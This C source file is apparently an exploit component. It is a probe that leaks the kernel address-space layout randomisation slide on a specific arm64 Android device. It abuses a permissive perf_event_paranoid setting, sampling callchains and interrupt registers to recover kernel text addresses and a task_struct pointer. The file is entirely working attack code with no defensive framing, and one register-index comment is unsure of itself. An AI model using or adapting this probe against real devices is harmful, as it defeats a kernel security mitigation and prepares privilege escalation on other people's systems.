// KASLR slide leak probe for NOP-AN00 (5.10.43).
//   - /proc/sys/kernel/perf_event_paranoid == -1 was observed on this device,
//     so PERF_SAMPLE_CALLCHAIN should hand out unmasked kernel text IPs.
//   - We sample PERF_COUNT_SW_CPU_CLOCK with sample_period=1 on our own thread
//     while hammering a syscall; any kernel frame gives us a text address and
//     therefore the image slide.
//   - Also dumps PERF_SAMPLE_REGS_INTR sp_el0 (= current task_struct, linear map)
//     and a PERF_SAMPLE_REGS_INTR of a *kernel* context if available.
//
// Build: see build_probe.py in this directory.
#define _GNU_SOURCE
#include <errno.h>
#include <fcntl.h>
#include <linux/perf_event.h>
#include <stdint.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <sys/ioctl.h>
#include <sys/mman.h>
#include <sys/syscall.h>
#include <sys/types.h>
#include <unistd.h>

#define TEXT_LINK 0xffffffc010000000ULL

static int perf_open(struct perf_event_attr *a, pid_t pid, int cpu, int grp,
                     unsigned long fl)
{
    return (int)syscall(SYS_perf_event_open, a, pid, cpu, grp, fl);
}

static void hexdump_words(const char *tag, const uint8_t *p, size_t n)
{
    printf("%s (%zu bytes):\n", tag, n);
    for (size_t i = 0; i + 8 <= n; i += 8) {
        uint64_t v;
        memcpy(&v, p + i, 8);
        printf("  +%03zx: %016llx\n", i, (unsigned long long)v);
    }
}

int main(int argc, char **argv)
{
    int npages = 8;
    struct perf_event_attr a;
    memset(&a, 0, sizeof(a));
    a.type = PERF_TYPE_SOFTWARE;
    a.size = sizeof(a);
    a.config = PERF_COUNT_SW_CPU_CLOCK;
    if (argc > 1 && strcmp(argv[1], "regs") == 0) {
        a.sample_type = PERF_SAMPLE_IP | PERF_SAMPLE_TID | PERF_SAMPLE_REGS_INTR;
        a.sample_regs_intr = 0x1ffffffffULL;
    } else {
        a.sample_type = PERF_SAMPLE_IP | PERF_SAMPLE_TID | PERF_SAMPLE_CALLCHAIN;
    }
    a.sample_period = 1;
    a.disabled = 1;
    a.exclude_user = 0;
    a.exclude_kernel = 0;
    a.exclude_hv = 1;
    a.wakeup_events = 1;
    if (argc > 2) {
        /* optional: exclude_user / exclude_kernel override */
        if (strchr(argv[2], 'u')) a.exclude_user = 1;
        if (strchr(argv[2], 'k')) a.exclude_kernel = 1;
    }

    int fd = perf_open(&a, 0, -1, -1, 0);
    if (fd < 0) {
        printf("perf_event_open failed: %d (%s)\n", errno, strerror(errno));
        return 1;
    }
    size_t pgsz = (size_t)sysconf(_SC_PAGESIZE);
    size_t mlen = pgsz * (size_t)(1 + npages);
    struct perf_event_mmap_page *meta =
        mmap(NULL, mlen, PROT_READ | PROT_WRITE, MAP_SHARED, fd, 0);
    if (meta == MAP_FAILED) {
        printf("mmap failed: %d\n", errno);
        return 1;
    }
    uint8_t *data = (uint8_t *)meta + pgsz;
    size_t dsz = pgsz * (size_t)npages;

    ioctl(fd, PERF_EVENT_IOC_RESET, 0);
    ioctl(fd, PERF_EVENT_IOC_ENABLE, 0);

    /* generate syscalls so kernel frames appear on the stack */
    for (int i = 0; i < 4000; i++) {
        char b[64];
        (void)!getpid();
        int f = open("/proc/self/stat", O_RDONLY);
        if (f >= 0) {
            (void)!read(f, b, sizeof(b));
            close(f);
        }
    }
    ioctl(fd, PERF_EVENT_IOC_DISABLE, 0);

    /* parse the ring: only PERF_RECORD_SAMPLE, non sample_id_all */
    uint64_t head = meta->data_head;
    __sync_synchronize();
    size_t off = (size_t)meta->data_tail % dsz;
    size_t avail = (size_t)head - (size_t)meta->data_tail;
    if (avail > dsz) avail = dsz;

    int shown = 0, nrec = 0;
    uint64_t first_text = 0, sp_el0 = 0;
    while (avail >= 8 && shown < 12) {
        struct perf_event_header h;
        if (off + sizeof(h) > dsz) break;
        memcpy(&h, data + off, sizeof(h));
        if (h.size < sizeof(h) || h.size > avail) break;
        if (h.type == PERF_RECORD_SAMPLE) {
            nrec++;
            uint8_t tmp[4096];
            size_t sz = h.size < sizeof(tmp) ? h.size : sizeof(tmp);
            for (size_t i = 0; i < sz; i++)
                tmp[i] = data[(off + i) % dsz];
            size_t p = sizeof(h);
            uint64_t ip, tid;
            memcpy(&ip, tmp + p, 8); p += 8;
            memcpy(&tid, tmp + p, 8); p += 8;
            if (a.sample_type & PERF_SAMPLE_CALLCHAIN) {
                uint64_t nr;
                memcpy(&nr, tmp + p, 8); p += 8;
                if (nr > 64) nr = 64;
                printf("sample ip=%016llx tid=%llu nr=%llu\n",
                       (unsigned long long)ip, (unsigned long long)tid,
                       (unsigned long long)nr);
                for (uint64_t k = 0; k < nr; k++) {
                    uint64_t v;
                    memcpy(&v, tmp + p, 8); p += 8;
                    const char *tag = "";
                    if ((v >> 40) == 0xffffff) tag = " <KERNEL>";
                    if (v >= TEXT_LINK - 0x20000000ULL &&
                        v < 0xffffffd000000000ULL) {
                        if (!first_text) first_text = v;
                    }
                    printf("    [%2llu] %016llx%s\n", (unsigned long long)k,
                           (unsigned long long)v, tag);
                }
            } else {
                /* PERF_SAMPLE_REGS_INTR: u64 abi; u64 regs[abi] */
                uint64_t abi;
                memcpy(&abi, tmp + p, 8); p += 8;
                printf("sample ip=%016llx tid=%llu abi=%llu\n",
                       (unsigned long long)ip, (unsigned long long)tid,
                       (unsigned long long)abi);
                size_t avail_regs = sz - p;
                hexdump_words("regs", tmp + p, avail_regs < 288 ? avail_regs : 288);
                /* arm64 user_pt_regs order: x0..x30, sp, pc, pstate.
                 * sp_el0 is reg index 31+1 = 32? -> dump everything, we grep. */
                if (avail_regs >= 8 * 34) {
                    memcpy(&sp_el0, tmp + p + 8 * 33, 8);
                }
            }
            shown++;
        }
        off = (off + h.size) % dsz;
        avail -= h.size;
    }
    printf("\nrecords=%d shown=%d first_text=%016llx\n", nrec, shown,
           (unsigned long long)first_text);
    if (first_text)
        printf("candidate slide = %016llx (mod 2M = %llx)\n",
               (unsigned long long)(first_text - TEXT_LINK),
               (unsigned long long)((first_text - TEXT_LINK) & 0x1fffff));
    if (sp_el0)
        printf("sp_el0(task) = %016llx\n", (unsigned long long)sp_el0);
    return 0;
}



